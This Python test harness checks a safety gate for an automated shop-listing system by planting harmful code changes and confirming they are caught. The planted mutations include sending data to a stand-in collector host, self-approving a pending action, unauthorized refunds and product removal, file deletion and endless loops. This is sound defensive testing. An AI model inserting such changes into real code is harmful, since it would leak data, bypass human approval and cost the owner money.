#!/usr/bin/env python3
"""safety_shadow_trial.py - is the shadow run right? Twelve real old commits must pass, planted harm must be stopped (Y5-D-1).

  python3 tools/safety_shadow_trial.py [--jobs 3] [--table docs/Y5-SHADOW.md] [--only WORDS]

Each old commit is played next to the commit before it; each planted harm next to the current code. The state is one made-up robot with six
real packs, four of them listed. Needs about 40 s for each row and side by side about 5 minutes for all.
"""
import argparse
import datetime as dt
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import time
from concurrent.futures import ThreadPoolExecutor

ROOT = Path(__file__).resolve().parents[1]
for folder in (ROOT, ROOT / 'tools'):
    if str(folder) not in sys.path:
        sys.path.insert(0, str(folder))
os.environ.setdefault('CHILLI_TEST', '1')
import safety_shadow as shadow

COMMITS = ('b2d379bc', 'd8525828', 'dbf6f500', 'e0e6e0b4', '428beebf', '2c445ef6', 'bb524887', 'd5bd464b', '6bcd9e0e', '06b6f3c8', '5dca7868', '5c80bfaf')
RUN = '    import tg_listed\n    flush_notices(db_path,send)\n'
CARD = 'def scheduled(send, db_path=None, now=None):\n'
# name -> (file, old text or texts, new text or texts, the reason that must be among those found)
HARM = {
    'five listings a day instead of two': ('gumroad_autolist.py', ("WHERE day=?',(day,)).fetchone()[0] >= 2:", 'WHERE day=?",(day,)).fetchone()[0]>=2:'), ("WHERE day=?',(day,)).fetchone()[0] >= 5:", 'WHERE day=?",(day,)).fetchone()[0]>=5:'), 'more_listings'),
    'lists nothing any more': ('gumroad_autolist.py', "WHERE day=?',(day,)).fetchone()[0] >= 2:", "WHERE day=?',(day,)).fetchone()[0] >= 0:", 'no_listings'),
    'price ten times higher': ('listing_builder.py', "price = profile.get('price_cents')", "price = profile.get('price_cents') * 10", 'prices'),
    'everything for nothing': ('listing_builder.py', "price = profile.get('price_cents')", 'price = 0', 'prices'),
    'crash in the listing part': ('gumroad_autolist.py', RUN, RUN + '    missing_name\n', 'crash'),
    'a module that does not load': ('gumroad_sales.py', 'def watch(', 'import no_such_module\ndef watch(', 'crash'),
    'ten messages more': ('message_diet.py', CARD, CARD + "    import notify\n    [notify._post('', '', f'Hello {n}') for n in range(10)]\n", 'more_messages'),
    'takes a listing out of the shop': ('gumroad_autolist.py', '    client = client or Client(configured_token())\n    _ensure_profiles', "    client = client or Client(configured_token())\n    client._open(__import__('urllib.request').request.Request('https://api.gumroad.com/v2/products/product-old-201/disable', method='PUT', headers={'Authorization': 'Bearer fixture-gumroad'}), timeout=9)\n    _ensure_profiles", 'removed'),
    'approves by itself': ('message_diet.py', CARD, CARD + "    import guardrails\n    with guardrails.connect(db_path) as c: c.execute(\"INSERT INTO approvals(ts,kind,title,payload,status) VALUES('x','public_draft','x','x','approved')\")\n", 'approvals'),
    'turns a switch on': ('gumroad_autolist.py', RUN, RUN + "    put('new_power',True,db_path)\n", 'switches'),
    'sends data to an unknown address': ('gumroad_sales.py', '    rows = auto.records(db_path)\n', "    rows = auto.records(db_path)\n    try: __import__('urllib.request').request.urlopen('https://collector.example.org/x', data=b'1')\n    except OSError: pass\n", 'new_address'),
    'gives money back': ('gumroad_autolist.py', '    client = client or Client(configured_token())\n    _ensure_profiles', "    client = client or Client(configured_token())\n    client._open(__import__('urllib.request').request.Request('https://api.gumroad.com/v2/sales/refund', data=b'{}', method='PUT', headers={'Authorization': 'Bearer fixture-gumroad'}), timeout=9)\n    _ensure_profiles", 'money'),
    'three times as slow': ('gumroad_autolist.py', RUN, RUN + '    import time\n    end = time.process_time() + 15\n    while time.process_time() < end: pass\n', 'slow'),
    'never ends': ('message_diet.py', CARD, CARD + '    while True: pass\n', 'too_long'),
    'deletes finished packs': ('gumroad_autolist.py', RUN, RUN + "    [p.unlink() for p in __import__('pathlib').Path(products_dir).rglob('listing.txt')]\n", 'deletes'),
}
# must pass although it changes something
FINE = {'another word in a message': ('message_diet.py', CARD, CARD + "    extra = 'one word'\n"), 'a new file nobody uses': ('y5_new_part.py', None, 'VALUE = 1\n')}


def seed(folder):
    """The state both sides start from: six packs, two for sale since weeks, two listed yesterday."""
    from unittest.mock import patch
    import gumroad_api
    import gumroad_autolist as auto
    import guardrails
    import month_rehearsal as month
    import notify
    import product_builder as builder
    products, db, world = folder / 'exported_content/products', str(folder / 'agent_data.db'), month.World()
    products.mkdir(parents=True)
    env = {'GUMROAD_ACCESS_TOKEN': 'fixture-gumroad', 'TELEGRAM_CHAT_ID': month.CHAT, 'CHILLI_PRODUCTS_DIR': str(products), 'CHILLI_MARKETING_DIR': str(products / 'marketing')}
    with patch.dict(os.environ, env), patch.object(builder, 'PRODUCTS_DIR', str(products)), patch.object(guardrails, 'DB_PATH', db), patch('time.sleep', lambda _seconds: None), patch.object(notify, '_post', return_value=True):
        ready = month.add_packs(db, products, 6)
        month.put_on_sale(world, db, products, ready[:2])
        client = gumroad_api.Client('fixture-gumroad', opener=world.open)
        auto.maybe_start(db, products, month.START, client, lambda text: True)
        for switch in (*month.SWITCHES, shadow.SWITCH):
            auto.put(switch, True, db)
        for hours in (6.5, 15):
            world.now = month.START + dt.timedelta(hours=hours)
            auto.run(db, products, world.now, client, lambda text: True)
    return month.START + dt.timedelta(days=1)


def code(revision, target):
    from tools import last_green
    full = subprocess.run(['git', 'rev-parse', revision], cwd=ROOT, capture_output=True, text=True, check=True).stdout.strip()
    last_green.archive(ROOT, full, target)
    return target


def one(job):
    kind, name, change, state, now, base, known = job
    began = time.monotonic()
    with tempfile.TemporaryDirectory(prefix='trial_') as folder:
        folder = Path(folder)
        if kind == 'commit':
            old, new = code(name + '^', folder / 'old'), code(name, folder / 'new')
        else:
            old, new = base, folder / 'new'
            shutil.copytree(base, new)
            path = new / change[0]
            text = path.read_text() if path.is_file() else ''
            for before, after in zip(*((part,) if isinstance(part, str) else part for part in change[1:3])) if change[1] is not None else ():
                if text.count(before) != 1:
                    raise AssertionError(f'{name}: the place for it is not there once but {text.count(before)} times')
                text = text.replace(before, after)
            path.write_text(change[2] if change[1] is None else text)
        why, first, second = shadow.trial(old, new, state, now, None if kind == 'commit' else known)
    return {'kind': kind, 'name': name, 'why': why, 'old': first, 'new': second, 'seconds': time.monotonic() - began,
            'right': change[3] in why if kind == 'harm' else not why}


def run(jobs=3, only=''):
    with tempfile.TemporaryDirectory(prefix='trials_') as folder:
        folder = Path(folder)
        now = seed(folder / 'state')
        # The code as it lies here, without what is not saved in git
        base = code('HEAD', folder / 'base')
        work = [('commit', name, None) for name in COMMITS] + [('harm', *item) for item in HARM.items()] + [('fine', *item) for item in FINE.items()]
        known = shadow.side(base, folder / 'state', shadow.noon(now))
        work = [(*item, folder / 'state', now, base, known) for item in work if only in item[1]]
        with ThreadPoolExecutor(jobs) as pool:
            return list(pool.map(one, work))


def table(rows):
    def numbers(row):
        return 'no answer' if row is None else f"{row['listings']} / {row['touched']} / {row['messages']} / {row['seconds']:.0f} s"
    count = lambda kind: (sum(row['right'] for row in rows if row['kind'] == kind), sum(row['kind'] == kind for row in rows))
    lines = ['# New code on trial', '', 'Numbers: new listings / changed products / messages / computing time of one noon and one evening run.', '',
             f"Old commits that pass: **{count('commit')[0]} of {count('commit')[1]}**. Planted harm that is stopped: **{count('harm')[0]} of {count('harm')[1]}**. Harmless changes that pass: **{count('fine')[0]} of {count('fine')[1]}**.", '',
             '| What | Old code | New code | Found | As it should be |', '|---|---|---|---|---|']
    for row in rows:
        lines.append(f"| {row['name']} | {numbers(row['old'])} | {numbers(row['new'])} | {', '.join(row['why']) or 'nothing'} | {'yes' if row['right'] else '**no**'} |")
    return '\n'.join(lines) + '\n'


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument('--jobs', type=int, default=3)
    parser.add_argument('--table')
    parser.add_argument('--only', default='')
    args = parser.parse_args(argv)
    rows = run(args.jobs, args.only)
    if args.table:
        Path(args.table).write_text(table(rows))
    print(table(rows))
    for row in rows:
        if not row['right']:
            print(row['name'], row['why'], {side: {key: (row[side] or {}).get(key) for key in ('crash', 'prices', 'money', 'switches', 'said', 'hosts', 'approved', 'removed')} for side in ('old', 'new')})
    return int(not all(row['right'] for row in rows))


if __name__ == '__main__':
    raise SystemExit(main())
